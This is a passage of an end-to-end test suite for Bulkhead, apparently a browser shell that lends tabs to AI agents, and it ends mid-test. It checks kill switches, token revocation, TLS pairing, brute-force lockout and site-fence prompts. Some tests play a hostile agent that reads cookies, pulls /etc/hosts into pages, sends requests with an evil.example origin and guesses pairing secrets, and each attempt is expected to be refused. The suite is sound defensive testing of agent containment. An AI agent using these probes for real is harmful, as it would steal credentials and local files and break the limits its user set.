      const marks = `JSON.stringify([...document.querySelectorAll('[data-k="appgroup-grp-ops"] .app')].map((a) => a.classList.contains('lent')))`;
      const barNow = await app.seen(`${marks} === '[false,true]'`, 'the app bar to show one app back').then(() => '[false,true]', () => dom(marks));
      check('one app can be returned out of a lent group: it is yours again, and the rest of the group stays lent', appMenu.includes('Return to Alpha') && appMenu.includes('Return All of Ops to Alpha') && Boolean(partly) && !partly.items.includes(ACCT) && partly.items.includes(P1) && barNow === '[false,true]' && (await who(ACCT)) === 'Signed in as alice' && (await app.ctl('shieldOf', { id: ACCT })).guard === null, { appMenu, partly, barNow });
      await app.choose('agent-group', partly.id, 'Return All to Alpha');
      await waitFor(async () => !(await lent()).some((g) => g.kind === 'group'), 4000, 'the group to come back');
      const whole = await app.seen(`document.querySelector('[data-k="appgroup-grp-ops"]').classList.contains('lent') === false && ${marks} === '[false,false]'`, 'the group to be drawn as yours').catch(() => false);
      check('Return All on the group brings back the rest', whole === true);

      // Return All on a space under an agent, and on an agent.
      await lend('tab', work.id, 'ag-claude');
      await lend('tab', spare.id, 'ag-claude');
      await lend('app', 'app:sp-alpha:app-long', 'ag-claude');
      const three = (await lent()).filter((g) => g.agent === 'ag-claude').length;
      await app.choose('agent-space', 'ag-claude|sp-alpha', 'Return All to Alpha');
      await waitFor(async () => (await lent()).every((g) => g.agent !== 'ag-claude'), 4000, "everything of Alpha's to come back");
      const others = await lent();
      check("Return All on a space under an agent brings back everything that agent has from it, and nothing else: its own tab stays, and so does the other agent's page", three === 3 && others.length === 1 && others[0].agent === 'ag-codex' && (await targets(cc)).length === 1 && (await targets(xc)).length === 3, { three, others: others.map((g) => g.agent) });
      await lend('tab', work.id, 'ag-claude');
      await lend('tab', vtab.id, 'ag-claude').catch(() => null);
      await app.choose('agent', 'ag-claude', 'Return All from Claude');
      await waitFor(async () => (await lent()).every((g) => g.agent !== 'ag-claude'), 4000, 'everything to come back from Claude');
      check('Return All on an agent brings back everything it has', (await lent()).length === 1);

      // And the agent can give back what it is finished with.
      await lend('tab', work.id, 'ag-claude');
      const gave = await cm.call('hand_back', { tab: work.id });
      await waitFor(async () => (await lent()).every((g) => !g.items.includes(work.id)), 4000, 'the tab to come back');
      const last = (await app.ctl('activity')).filter((e) => e.item === work.id).at(-1);
      check('the agent can hand back what it is finished with, and the log says it did', !gave.isError && /handed it back/.test(last?.detail ?? ''), last);
    });

    /* --- per-space policy --- */
    await attempt('a space that lends nothing', async () => {
      await inSpace('sp-vault');
      const to = (await app.menu('tab', vtab.id)).find((i) => i.label === 'Warp to')?.submenu ?? [];
      await app.command({ type: 'warp', what: 'tab', id: vtab.id, agent: 'ag-claude' });
      const st = await state();
      check("a space whose policy says so lends nothing: the menu says why, and a warp is refused", to.length === 4 && to.every((i) => !i.enabled) && to.slice(0, 2).every((i) => /Vault doesn't lend its pages to agents/.test(i.label)) && /Not lent: Vault doesn't lend its pages to agents/.test(st.shell.notice ?? '') && (await lent()).every((g) => g.space !== 'sp-vault'), { to, notice: st.shell.notice });
      await app.command({ type: 'dismiss-notice' });
      await inSpace('sp-alpha');
      // The policy changing under something that is lent brings it back.
      await lend('tab', work.id, 'ag-claude', { mode: 'scripted' });
      const live = await attachTo(cc, '/work');
      const yaml = fs.readFileSync(env.config, 'utf8');
      fs.writeFileSync(env.config, yaml.replace('  - id: sp-alpha\n    name: Alpha\n    color: "#46b98f"\n', '  - id: sp-alpha\n    name: Alpha\n    color: "#46b98f"\n    agent: { allow_warp: false }\n'));
      const back = await waitFor(async () => (await lent()).every((g) => g.space !== 'sp-alpha'), 8000, 'what Alpha lent to come back').then(() => true, () => false);
      const cut = await cc.send('Runtime.evaluate', { expression: '1' }, live.sessionId);
      check('when a space stops lending in the config, what it had lent comes back at once and the agent is cut off', back && Boolean(cut.error) && /came back from Claude/.test((await state()).shell.notice ?? ''), { cut: cut.error, notice: (await state()).shell.notice });
      // Alpha's line is the first of its kind in the file; Vault keeps its own.
      const changed = fs.readFileSync(env.config, 'utf8');
      const undone = changed.replace('    color: "#46b98f"\n    agent: { allow_warp: false }\n', '    color: "#46b98f"\n');
      if (undone === changed) throw new Error("the config no longer reads as the test wrote it, so Alpha's policy can't be put back");
      fs.writeFileSync(env.config, undone);
      await waitFor(async () => (await app.menu('tab', work.id)).find((i) => i.label === 'Warp to')?.submenu?.[0]?.enabled === true, 8000, 'Alpha to lend again');
      await app.command({ type: 'dismiss-notice' });
    });

    /* --- the kill switch --- */
    await attempt('the kill switch', async () => {
      await lend('tab', work.id, 'ag-claude');
      const live = await attachTo(cc, '/work');
      const before = { claude: (await targets(cc)).length, codex: (await targets(xc)).length, lent: (await lent()).length };
      const slow = cc.send('Runtime.evaluate', { expression: 'new Promise((r) => setTimeout(() => r("late"), 1200))', awaitPromise: true, returnByValue: true }, live.sessionId);
      const sent = Date.now();
      await app.click('kill-switch');
      const [a, b] = await Promise.all([Promise.race([cc.closed, nap(4000).then(() => null)]), Promise.race([xc.closed, nap(4000).then(() => null)])]);
      const late = await Promise.race([slow, nap(1800).then(() => ({ nothing: true }))]);
      const st = await state();
      check('the kill switch, from the agent area, returns everything from every agent and ends every connection', before.lent === 2 && Boolean(a) && Boolean(b) && (await lent()).length === 0 && !late.result && /Everything is back from every agent/.test(st.shell.notice ?? ''), { before, closed: [a && a.at - sent, b && b.at - sent], notice: st.shell.notice });
      const workShield = await app.ctl('shieldOf', { id: work.id });
      const bworkShield = await app.ctl('shieldOf', { id: bwork.id });
      const lentMarksCleared = await waitFor(
        async () => (await dom(`document.querySelectorAll('.tab.lent, .app.lent, .grp.lent').length`)) === 0,
        2000,
        'lent marks to clear from the shell DOM after kill switch',
      ).then(() => true, () => false);
      const lentMarks = lentMarksCleared ? 0 : await dom(`document.querySelectorAll('.tab.lent, .app.lent, .grp.lent').length`);
      check(
        'your pages are yours again, and no page is still held, covered or attached',
        st.items.filter((i) => i.spaceId === 'sp-alpha' || i.spaceId === 'sp-bravo').every((i) => i.agent === null) &&
          workShield.channel === false &&
          bworkShield.channel === false &&
          bworkShield.guard === null &&
          lentMarks === 0,
        { workShield, bworkShield, lentMarks },
      );
      const oldMcp = await cm.call('list_tabs').catch((e) => ({ error: e.message }));
      check('an MCP conversation that was open is over too', oldMcp.status === 404 || Boolean(oldMcp.error), { status: oldMcp.status, error: oldMcp.error });
      await app.command({ type: 'dismiss-notice' });
      // M-8: Kill switch latches MCP OFF so tokens cannot reconnect until explicitly re-enabled.
      const latched = await agents();
      check('M-8: kill switch latches MCP off and closes the local listener until re-enabled', latched.mcp.on === false && latched.local === null, latched);
      await app.choose('agents', null, 'MCP On');
      await waitFor(async () => Boolean((await agents()).local?.port), 5000, 'local listener to reopen after MCP On');
      localPort = (await agents()).local.port;
      // A token outlives the kill switch once MCP is explicitly turned back on.
      const again = await connect(localPort, claude.token);
      const mineAgain = await targets(again);
      check('afterwards the agent can connect again with its token, and finds nothing of yours: only a tab of its own', mineAgain.length === 1 && mineAgain[0].url.includes('/account') && (await targets(await connect(localPort, codex.token))).length === 0, mineAgain.map((t) => t.url));
      const menus = { bar: (await app.menu('agents')).map((i) => i.label), agent: (await app.menu('agent', 'ag-claude')).map((i) => i.label), space: (await app.menu('space', 'sp-alpha')).map((i) => i.label) };
      check('the menus offer the kill switch, Return Everything, tokens, pairing, the helper and the activity log', menus.bar.includes('Kill Switch: Return Everything and Disconnect Every Agent') && menus.bar.includes('Return Everything from Every Agent') && menus.bar.includes('Pair an Agent') && menus.bar.includes('Save the bulkhead-connect Helper…') && menus.bar.includes('Export Activity Log…') && menus.agent.includes('Replace Its Token…') && menus.agent.includes('Take Its Token Away') && menus.agent.includes('Return All from Claude') && menus.space.includes('Export Agent Activity in Alpha…'), menus);
    });

    /* --- tokens: replaced and taken away --- */
    await attempt('tokens', async () => {
      const live = await connect(localPort, codex.token);
      const fresh = await app.ctl('agentToken', { agent: 'ag-codex' });
      const dropped = await Promise.race([live.closed, nap(3000).then(() => null)]);
      const old = await request(localPort, 'GET', `/agent/${codex.token}/json/version`);
      const now = await request(localPort, 'GET', `/agent/${fresh.token}/json/version`);
      check('a new token for an agent ends what was connected with the old one, which stops working at once', Boolean(dropped) && old.status === 404 && now.status === 200 && fresh.token !== codex.token, { old: old.status, now: now.status });
      const live2 = await connect(localPort, fresh.token);
      await app.ctl('agentRevoke', { agent: 'ag-codex' });
      const dropped2 = await Promise.race([live2.closed, nap(3000).then(() => null)]);
      const after = await request(localPort, 'GET', `/agent/${fresh.token}/json/version`);
      check("taking an agent's token away disconnects it and leaves it no way in; the other agent's token still works", Boolean(dropped2) && after.status === 404 && (await request(localPort, 'GET', `/agent/${claude.token}/json/version`)).status === 200 && (await listening(localPort)), after.status);
    });

    /* --- an agent on another machine: pairing --- */
    const helper = path.join(ROOT, 'dist-test', 'bulkhead-connect.cjs');
    const runHelper = (args, ms = 20000) =>
      new Promise((resolve) => {
        const child = spawn(process.execPath, [helper, ...args], { env: { ...process.env, HOME: env.home }, stdio: ['ignore', 'pipe', 'pipe'] });
        let out = '';
        child.stdout.on('data', (d) => (out += d));
        child.stderr.on('data', (d) => (out += d));
        const timer = setTimeout(() => child.kill('SIGKILL'), ms);
        child.once('exit', (code) => {
          clearTimeout(timer);
          resolve({ code, out });
        });
      });
    let atlas = null; // the helper's saved state: its token and its port on "the agent's machine"
    let running = null;
    const helperSays = () => running?.out ?? '';
    const startHelper = () => {
      const child = spawn(process.execPath, [helper, 'run', '--name', 'atlas'], { env: { ...process.env, HOME: env.home }, stdio: ['ignore', 'pipe', 'pipe'] });
      const r = { child, out: '' };
      child.stdout.on('data', (d) => (r.out += d));
      child.stderr.on('data', (d) => (r.out += d));
      helpers.push(child);
      running = r;
      return r;
    };
    const stopHelper = async () => {
      if (!running) return;
      const { child } = running;
      const gone = new Promise((r) => child.once('exit', r));
      child.kill('SIGTERM');
      await Promise.race([gone, nap(3000)]);
      child.kill('SIGKILL');
    };
    await attempt('pairing', async () => {
      const offer = await app.ctl('pair', { agent: 'ag-atlas' });
      const open = await agents();
      check('a pairing code opens the listener for other machines, for as long as the code waits, on a network MCP is set to listen on; the code names this Mac\'s address there', /^bhk1_/.test(offer.code ?? '') && offer.host === '127.0.0.1' && offer.port === remotePort && offer.network === 'Tailscale' && offer.also.length === 0 && open.remote?.port === remotePort && JSON.stringify(open.remoteOn) === JSON.stringify([{ host: '127.0.0.1', port: remotePort, network: 'tailscale' }]) && open.waiting.some((w) => w.agent === 'ag-atlas') && (await listening(remotePort)), { ...offer, code: 'x' });
      const old = await tlsKnock(remotePort, { maxVersion: 'TLSv1.2' });
      const plain = await request(remotePort, 'GET', '/json/version').then((r) => `answered ${r.status}`, (e) => `failed: ${e.code ?? e.message}`);
      const stranger = await tlsKnock(remotePort);
      console.log(`      (a stranger at the listener: TLS 1.2 -> ${old.how}; plain HTTP -> ${plain}; TLS 1.3 with no key -> ${stranger.how} after ${stranger.protocol}, ${stranger.heard} bytes heard)`);
      check('it speaks TLS 1.3 and nothing else: an older TLS gets no connection, plain HTTP gets no answer, and a stranger who says nothing is told nothing and dropped', old.secure === false && plain.startsWith('failed') && stranger.heard === 0 && stranger.how !== 'still open' && (stranger.secure === false || stranger.protocol === 'TLSv1.3'), { old, plain, stranger });
      const paired = await runHelper(['pair', offer.code, '--name', 'atlas', '--port', String(helperPort)]);
      const file = path.join(env.home, '.bulkhead-connect', 'atlas.json');
      atlas = fs.existsSync(file) ? JSON.parse(fs.readFileSync(file, 'utf8')) : null;
      const now = await agents();
      check('the helper pairs with the code: both ends keep what they need, and the helper\'s own file is for its owner only', paired.code === 0 && Boolean(atlas) && atlas.listen === helperPort && /^bhc1_/.test(atlas.token) && (fs.statSync(file).mode & 0o777) === 0o600 && now.pairings.includes('ag-atlas') && now.list.find((a) => a.id === 'ag-atlas').paired === true, paired.out.slice(0, 300));
      await waitFor(async () => !(await listening(remotePort)), 4000, 'the listener to close').catch(() => {});
      check('pairing lends nothing, and with the code used and nothing lent nothing listens for other machines', (await lent()).length === 0 && (await agents()).remote === null && !(await listening(remotePort)) && (await agents()).waiting.length === 0);
      const again = await runHelper(['pair', offer.code, '--name', 'second', '--port', String(helperPort + 1)], 15000);
      check('a pairing code works once: the same code again pairs nobody', again.code !== 0 && !fs.existsSync(path.join(env.home, '.bulkhead-connect', 'second.json')) && JSON.stringify((await agents()).pairings) === JSON.stringify(['ag-atlas']), again.out.slice(0, 200));
      const statePaths = await app.ctl('paths');
      const disk = fs.readFileSync(statePaths.state, 'utf8');
      check("Bulkhead keeps the helper's public key and never the code", !disk.includes(offer.code) && /"pairings"/.test(disk) && !disk.includes(atlas.token));

      // A stranger that speaks the helper's own protocol, with a key of its own, while a code
      // waits for another agent: it can wait, or guess at the secret.
      const offer2 = await app.ctl('pair', { agent: 'ag-nightly' });
      const outsider = createIdentity('stranger');
      const speaks = { key: outsider.key, cert: outsider.cert, ALPNProtocols: [LINK_PROTOCOL], minVersion: 'TLSv1.3' };
      const guess = () => tlsKnock(remotePort, speaks, encodeFrame({ t: 'pair', secret: crypto.randomBytes(18).toString('base64url') }));
      const silent = await tlsKnock(remotePort, speaks);
      const wrongSecret = await guess();
      const mid = await agents();
      console.log(`      (a stranger with a key of its own: saying nothing -> ${silent.how}, ${silent.heard} bytes heard; a wrong secret -> ${JSON.stringify(wrongSecret.frames)})`);
      check('a stranger with a key of its own gets nothing by waiting, and a wrong secret gets no answer at all, only the door: neither pairs anyone', silent.heard === 0 && silent.how !== 'still open' && wrongSecret.how !== 'still open' && wrongSecret.heard === 0 && wrongSecret.frames.length === 0 && JSON.stringify(mid.pairings) === JSON.stringify(['ag-atlas']) && mid.connected.length === 0, { silent, wrongSecret, pairings: mid.pairings });
      for (let i = 0; i < 4; i++) await guess();
      await waitFor(async () => !(await listening(remotePort)), 4000, 'the listener to close').catch(() => {});
      const shut = await agents();
      check("five wrong tries within a minute cancel the waiting code and close the listener: a pairing secret can't be guessed at", shut.waiting.length === 0 && shut.remote === null && !(await listening(remotePort)) && JSON.stringify(shut.pairings) === JSON.stringify(['ag-atlas']), { waiting: shut.waiting, remote: shut.remote });
      const late = await runHelper(['pair', offer2.code, '--name', 'nightly', '--port', String(helperPort + 2)], 15000);
      check('and the code that was cancelled pairs nobody afterwards', late.code !== 0 && !(await agents()).pairings.includes('ag-nightly') && !fs.existsSync(path.join(env.home, '.bulkhead-connect', 'nightly.json')), late.out.slice(0, 200));
    });

    /* --- an agent on another machine: nothing to reach until something is lent --- */
    let rm = null; // MCP through the helper
    await attempt('remote warp', async () => {
      startHelper();
      await waitFor(() => listening(helperPort), 8000, 'the helper to serve on the agent\'s machine');
      rm = mcpClient(helperPort, atlas.token);
      await rm.init();
      const idle = await rm.call('list_tabs');
      const idleCdp = await request(helperPort, 'GET', `/agent/${atlas.token}/json/version`);
      const idleWs = await cdpConnect(`ws://127.0.0.1:${helperPort}/agent/${atlas.token}/devtools/browser/bulkhead`).then(
        (c) => {
          c.close();
          return 'let in';
        },
        (e) => e.message,
      );
      check("paired and running, with nothing lent: the helper answers its agent by itself (no tabs; no browser to attach to) and Bulkhead isn't listening", !idle.isError && /[Nn]othing is lent|no tabs/.test(idle.text) && idleCdp.status === 503 && idleWs === 'status 503' && !(await listening(remotePort)) && (await agents()).connected.length === 0, { idle: idle.text, cdp: idleCdp.status, ws: idleWs });
      const noToken = await request(helperPort, 'GET', '/json/version');
      const fromPage = await request(helperPort, 'GET', `/agent/${atlas.token}/json/version`, { origin: 'https://evil.example' });
      check("the helper's own endpoints want its token, and no web page can use them", noToken.status === 404 && fromPage.status === 404, [noToken.status, fromPage.status]);

      // The listener is open for another reason (a code for another agent), and this helper,
      // paired and holding nothing, is turned away at the TLS level and not counted against it.
      await app.ctl('pair', { agent: 'ag-nightly' });
      await waitFor(() => /is there, and nothing is lent to this agent/.test(helperSays()), 9000, 'the helper to knock and be turned away');
      const during = await agents();
      check('with the listener open for another reason, a paired agent that holds nothing is turned away before anything is said, and that is no mark against the code that waits', during.connected.length === 0 && during.list.find((a) => a.id === 'ag-atlas').links === 0 && during.waiting.some((w) => w.agent === 'ag-nightly') && during.remote?.port === remotePort && (await request(helperPort, 'GET', `/agent/${atlas.token}/json/version`)).status === 503, { connected: during.connected, waiting: during.waiting });
      await app.ctl('cancelPair', { agent: 'ag-nightly' });
      await waitFor(async () => !(await listening(remotePort)), 4000, 'the listener to close');
      check('cancelling the code closes the listener again', (await agents()).remote === null);

      // Lend it something, from the window.
      await inSpace('sp-alpha');
      await app.page(work.id, `location.href = ${JSON.stringify(`${site.url}/work`)}`);
      await waitFor(async () => (await app.page(work.id, 'document.readyState + location.pathname')) === 'complete/work', 6000, 'the page to load');
      await app.choose('tab', work.id, 'Warp to', 'Atlas…');
      const sheet = await app.seen(`(() => { const f = document.querySelector('[data-k="warp-sheet"]'); return f && f.querySelector('[data-k="warp-agent"]').value === 'ag-atlas' ? { mode: f.querySelector('[data-k="warp-mode"]').value, sites: f.querySelector('[data-k="warp-sites"]').value, far: f.querySelector('[data-k="warp-remote"]')?.textContent ?? null } : null; })()`, 'the sheet');
      check('lending to an agent on another machine starts narrower: no scripts, and only the site the page is on', sheet.mode === 'interactive' && sheet.sites === '127.0.0.1' && sheet.far === 'remote host', sheet);
      await app.click('warp-go');
      const grant = await waitFor(async () => (await lent()).find((g) => g.agent === 'ag-atlas'), 5000, 'the tab to be lent');
      check('with something lent to it, Bulkhead listens for it', grant.remote === true && grant.mode === 'interactive' && JSON.stringify(grant.sites) === JSON.stringify(['127.0.0.1']) && (await listening(remotePort)), grant);
      await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'the helper to connect');
      const banner = await app.seen(`/^(Connected|Working)$/.test(document.querySelector('[data-k="agent-ag-atlas"] small').textContent)`, 'the agent area to show it connected').catch(() => false);
      check('the helper connects by itself, as the agent it was paired as', banner === true && /connected to Bulkhead at 127\.0\.0\.1:\d+ as Atlas/.test(helperSays()), helperSays().slice(-300));

      const tabs = JSON.parse((await rm.call('list_tabs')).text).tabs;
      const snap = await rm.call('snapshot', { tab: work.id });
      const clicks = Number(await app.page(work.id, 'document.getElementById("n").textContent'));
      const clicked = await rm.call('act', { tab: work.id, action: 'click', ref: new RegExp('- button "Count"[^\\n]*\\[ref=(e\\d+)\\]').exec(snap.text)?.[1] });
      await waitFor(async () => Number(await app.page(work.id, 'document.getElementById("n").textContent')) === clicks + 1, 4000, 'the click to land').catch(() => {});
      check('through the helper the agent sees what it was lent and can work on it: the tab, read as the accessibility tree, and a click', tabs.length === 1 && tabs[0].tab === work.id && tabs[0].mode === 'interactive' && JSON.stringify(tabs[0].sites) === JSON.stringify(['127.0.0.1']) && /Signed in as alice/.test(snap.text) && !snap.text.includes('hunter2') && !clicked.isError && Number(await app.page(work.id, 'document.getElementById("n").textContent')) === clicks + 1, { tabs, clicked: clicked.text });
      const rc = await cdpConnect(`ws://127.0.0.1:${helperPort}/agent/${atlas.token}/devtools/browser/bulkhead`);
      clients.push(rc);
      const seen = await targets(rc);
      const rs = await attachTo(rc, '/work');
      const far = {
        script: refused(await rc.send('Runtime.evaluate', { expression: 'document.cookie' }, rs.sessionId)),
        cookies: refused(await rc.send('Network.getAllCookies', {}, rs.sessionId)),
        files: refused(await rc.send('DOM.setFileInputFiles', { files: ['/etc/hosts'], backendNodeId: 1 }, rs.sessionId)),
        drag: refused(await rc.send('Input.dispatchDragEvent', { type: 'drop', x: 1, y: 1, data: { items: [], files: ['/etc/hosts'], dragOperationsMask: 1 } }, rs.sessionId)),
        away: refused(await rc.send('Page.navigate', { url: `${other}/account` }, rs.sessionId)),
        newTab: refused(await rc.send('Target.createTarget', { url: `${site.url}/account` })),
        otherTab: Boolean((await rc.send('Target.attachToTarget', { targetId: spareTarget, flatten: true })).error),
      };
      const ax = await rc.send('Accessibility.getFullAXTree', {}, rs.sessionId);
      check("over CDP through the helper it has the same one page and the same limits, and no way to bring this Mac's files into it, open a tab of its own, or reach a tab it was not lent", seen.length === 1 && seen[0].targetId === workTarget && Object.values(far).every(Boolean) && (ax.result?.nodes?.length ?? 0) > 10, { far, seen: seen.map((t) => t.url) });
      check("nothing of any other agent's is there for it either", !(await rm.call('snapshot', { tab: bwork.id })).text.includes('bob') && (await rm.call('snapshot', { tab: bwork.id })).isError);

      // Return ends it here, and with nothing lent nothing listens.
      const at = rc.events.length;
      await app.choose('tab', work.id, 'Return to Alpha');
      const cut = await rc.event((e, i) => i >= at && e.method === 'Target.detachedFromTarget', 3000, 'the session to end').catch(() => null);
      const afterCut = await rc.send('Accessibility.getFullAXTree', {}, rs.sessionId);
      await waitFor(async () => !(await listening(remotePort)), 5000, 'the listener to close');
      await waitFor(async () => (await request(helperPort, 'GET', `/agent/${atlas.token}/json/version`)).status === 503, 5000, 'the helper to have nothing again');
      const nothing = await rm.call('list_tabs');
      check('Return cuts it off on the other machine too; with nothing lent the connection ends, nothing listens, and the helper has nothing to offer again', Boolean(cut) && Boolean(afterCut.error) && (await agents()).connected.length === 0 && (await agents()).remote === null && !/alice|\/work/.test(nothing.text), { afterCut: afterCut.error, nothing: nothing.text });

      // The kill switch ends a remote grant and its connection.
      await lend('tab', work.id, 'ag-atlas');
      await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'the helper to connect again');
      await app.command({ type: 'kill-switch' });
      const killed = await agents();
      check('the kill switch ends a remote grant and its connection at once, and closes the listener', killed.connected.length === 0 && killed.grants.filter((g) => g.kind !== 'own').length === 0 && killed.mcp.on === false && (await waitFor(async () => !(await listening(remotePort)), 4000, 'the listener to close').then(() => true, () => false)), killed.connected);
      await app.choose('agents', null, 'MCP On');
      await waitFor(async () => (await agents()).mcp.on === true, 4000, 'MCP re-enabled after remote kill switch');
      await app.command({ type: 'dismiss-notice' });
    });

    /* --- site-fence allow prompts, app-only remembered sites, and MCP block notices --- */
    await attempt('site-fence allow prompts, app-only remembered sites, and MCP block notices', async () => {
      let cdnAHits = 0;
      let cdnBHits = 0;
      const cdnServer = http.createServer((req, res) => {
        const host = String(req.headers.host || '').split(':')[0];
        if (host === 'cdn-b.app-assets.test') cdnBHits += 1;
        else cdnAHits += 1;
        res.writeHead(200, { 'content-type': 'application/json', 'access-control-allow-origin': '*', 'cache-control': 'no-store' });
        res.end(JSON.stringify({ pane: 'TRANSACTIONS_LOADED' }));
      });
      await new Promise((r) => cdnServer.listen(0, '127.0.0.1', r));
      const cdnPort = cdnServer.address().port;
      const cdnA = 'cdn-a.app-assets.test';
      const cdnB = 'cdn-b.app-assets.test';
      const siblingUrl = `http://${cdnB}:${cdnPort}/sibling.json?tok=123`;

      let unlistedHits = 0;
      const unlistedServer = http.createServer((req, res) => {
        unlistedHits += 1;
        res.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*', 'cache-control': 'no-store' });
        res.end('<p>unlisted</p>');
      });
      await new Promise((r) => unlistedServer.listen(0, '::1', r));
      const unlistedPort = unlistedServer.address().port;
      const loopbackUrl = `http://[::1]:${unlistedPort}/secret-path?tok=123`;

      try {
        await inSpace('sp-alpha');
        const P1 = 'app:sp-alpha:app-p1';
        await app.command({ type: 'open-app', id: P1 });
        await waitFor(async () => (await state()).items.find((i) => i.id === P1)?.state === 'awake', 6000, 'PageOne to open');
        const mfeUrl = `${site.url}/mfe?cdnPort=${cdnPort}&cdnHost=${cdnA}`;

        // 1) Promoted App lent to remote agent (fenced to 127.0.0.1): exact-host prompt below agent bubble with Allow & Remember, MCP reports pending.
        await lend('app', P1, 'ag-atlas');
        await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'Atlas helper to connect for app');
        await rm.call('navigate', { tab: P1, url: mfeUrl });
        await waitFor(async () => (await app.page(P1, 'document.getElementById("pane")?.textContent')) === 'BLOCKED', 6000, 'manifest fetch to be blocked while fenced');
        await waitFor(async () => (await state()).shell.sitePrompts.some((p) => p.site === cdnA), 5000, 'site prompt for cdn-a.app-assets.test');

        // Switch to another space (Bravo) and confirm the prompt remains anchored directly underneath the agent line.
        await inSpace('sp-bravo');
        const shellGeom = await app.shell(`(() => {
          const line = document.querySelector('[data-k="agent-line"]')?.getBoundingClientRect();
          const tabs = document.querySelector('.tabs')?.getBoundingClientRect();
          if (!line || !tabs) return null;
          return { lineRight: line.right, tabsBottom: tabs.bottom };
        })()`);
        const ovInfo = await app.ctl('overlayInfo');
        const promptDom = await app.ctl('evalOverlay', {
          js: `(() => {
            const p = document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"]');
            if (!p) return null;
            return {
              hasAllow: Boolean(p.querySelector('[data-k="sp-allow"]')),
              hasRemember: Boolean(p.querySelector('[data-k="sp-remember"]')),
              hasDeny: Boolean(p.querySelector('[data-k="sp-deny"]')),
              agent: p.querySelector('[data-k="sp-agent"]')?.textContent ?? '',
              title: p.querySelector('[data-k="sp-title"]')?.textContent ?? '',
              site: p.querySelector('[data-k="sp-site"]')?.textContent ?? '',
              types: p.querySelector('[data-k="sp-types"]')?.textContent ?? '',
              rawText: p.textContent ?? '',
            };
          })()`,
        });
        const geom =
          shellGeom && ovInfo?.attached && ovInfo.bounds && promptDom
            ? {
                topmost: ovInfo.topmost,
                belowTabs: ovInfo.bounds.y >= shellGeom.tabsBottom - 2,
                rightAligned: Math.abs(ovInfo.bounds.x + ovInfo.bounds.width - shellGeom.lineRight) <= 36,
                ...promptDom,
              }
            : null;
        check(
          'promoted App blocked cross-origin fetch shows exact-host allow prompt in floating overlay (even in another Space) with Allow & Remember and zero secret/path leakage',
          Boolean(geom) && geom.topmost && geom.belowTabs && geom.rightAligned && geom.hasAllow && geom.hasRemember && geom.hasDeny && geom.agent === 'Atlas' && geom.title === 'PageOne' && geom.site === cdnA && /xhr/.test(geom.types) && !/NEVERLOGME|assetMap/.test(geom.rawText),
          { geom, shellGeom, ovInfo, promptDom },
        );

        const listedPending = JSON.parse((await rm.call('list_tabs')).text);
        const snapPending = (await rm.call('snapshot', { tab: P1 })).text;
        check(
          'Remote Warp MCP list_tabs and snapshot explicitly inform the agent of the exact blocked host and permission requested from user',
          listedPending.tabs[0]?.blocked?.[0]?.site === cdnA && listedPending.tabs[0]?.blocked?.[0]?.status === 'permission_requested' && /Blocked by site fence: cdn-a\.app-assets\.test \(xhr\) — permission requested from user \(waiting for approval\)/.test(snapPending) && !/NEVERLOGME/.test(snapPending),
          { blocked: listedPending.tabs[0]?.blocked, snapHead: snapPending.slice(0, 320) },
        );

        // 2) Clicking Allow & Remember persists exact host on AppDef.sites, reloads page, manifest succeeds, sibling subdomain + loopback stay blocked, and future warp inherits cdn-a.
        await app.seenOverlay(`Boolean(document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"] [data-k="sp-remember"]'))`, 'Allow & Remember button in overlay DOM');
        await app.overlay(`document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"] [data-k="sp-remember"]').click()`);
        await waitFor(async () => (await state()).shell.sitePrompts.length === 0, 5000, 'prompt to clear after Allow & Remember');
        await waitFor(async () => (await app.page(P1, 'document.getElementById("pane")?.textContent')) === 'TRANSACTIONS_LOADED', 8000, 'reloaded app to render manifest content');
        await waitFor(() => /sites:[\s\S]*cdn-a\.app-assets\.test/.test(fs.readFileSync(env.config, 'utf8')), 4000, 'config flush with exact host on AppDef.sites');
        const diskCfg = fs.readFileSync(env.config, 'utf8');
        const snapAllowed = (await rm.call('snapshot', { tab: P1 })).text;
        const listedAllowed = JSON.parse((await rm.call('list_tabs')).text);
        check(
          'Allow & Remember adds exact host cdn-a.app-assets.test to the active grant and persists it to AppDef.sites on disk, reloads the app so the manifest renders, and clears the MCP block notice',
          cdnAHits >= 1 && /cdn-a\.app-assets\.test/.test(diskCfg) && !listedAllowed.tabs[0]?.blocked && /TRANSACTIONS_LOADED/.test(snapAllowed) && !/Blocked by site fence/.test(snapAllowed),
          { cdnAHits, hasBlocked: Boolean(listedAllowed.tabs[0]?.blocked), snapHead: snapAllowed.slice(0, 260) },
        );

        // H-1 & M-1 live in Chromium: sibling subdomain (POST + subFrame) AND loopback [::1] remain blocked, and [::1] is policy_blocked (no Allow button, backend refuses Allow).
        const sibPost = await app.page(P1, `window.__tryPost(${JSON.stringify(siblingUrl)})`);
        await app.page(P1, `window.__tryFrame(${JSON.stringify(siblingUrl)})`);
        const loopPost = await app.page(P1, `window.__tryPost(${JSON.stringify(loopbackUrl)})`);
        await app.seenOverlay(`Boolean(document.querySelector('[data-k="site-prompt"][data-site="[::1]"]'))`, 'loopback policy_blocked prompt in overlay DOM');
        const loopDom = await app.overlay(`(() => {
          const p = document.querySelector('[data-k="site-prompt"][data-site="[::1]"]');
          return p ? { status: p.dataset.status, allow: Boolean(p.querySelector('[data-k="sp-allow"]')), remember: Boolean(p.querySelector('[data-k="sp-remember"]')), policy: Boolean(p.querySelector('[data-k="sp-policy"]')) } : null;
        })()`);
        const p1Grant = (await lent()).find((g) => g.items.includes(P1));
        await app.command({ type: 'site-prompt', grant: p1Grant.id, site: '[::1]', decision: 'allow' });
        const loopNotice = (await state()).shell.notice ?? '';
        check(
          'sibling subdomain (POST and subFrame) stays blocked after allowing cdn-a, and loopback [::1] is policy_blocked with no Allow/Remember and backend refusal',
          sibPost === 0 && cdnBHits === 0 && loopPost === 0 && unlistedHits === 0 && loopDom?.status === 'policy_blocked' && !loopDom.allow && !loopDom.remember && loopDom.policy && /local or private|agent policy/i.test(loopNotice),
          { sibPost, cdnBHits, loopPost, unlistedHits, loopDom, loopNotice },
        );
        await app.command({ type: 'dismiss-notice' });

        // Return and re-warp the same promoted App: inherits cdn-a.app-assets.test automatically without blocking!
        await app.command({ type: 'return', id: P1 });
        await waitFor(async () => (await lent()).length === 0, 5000, 'app to return');
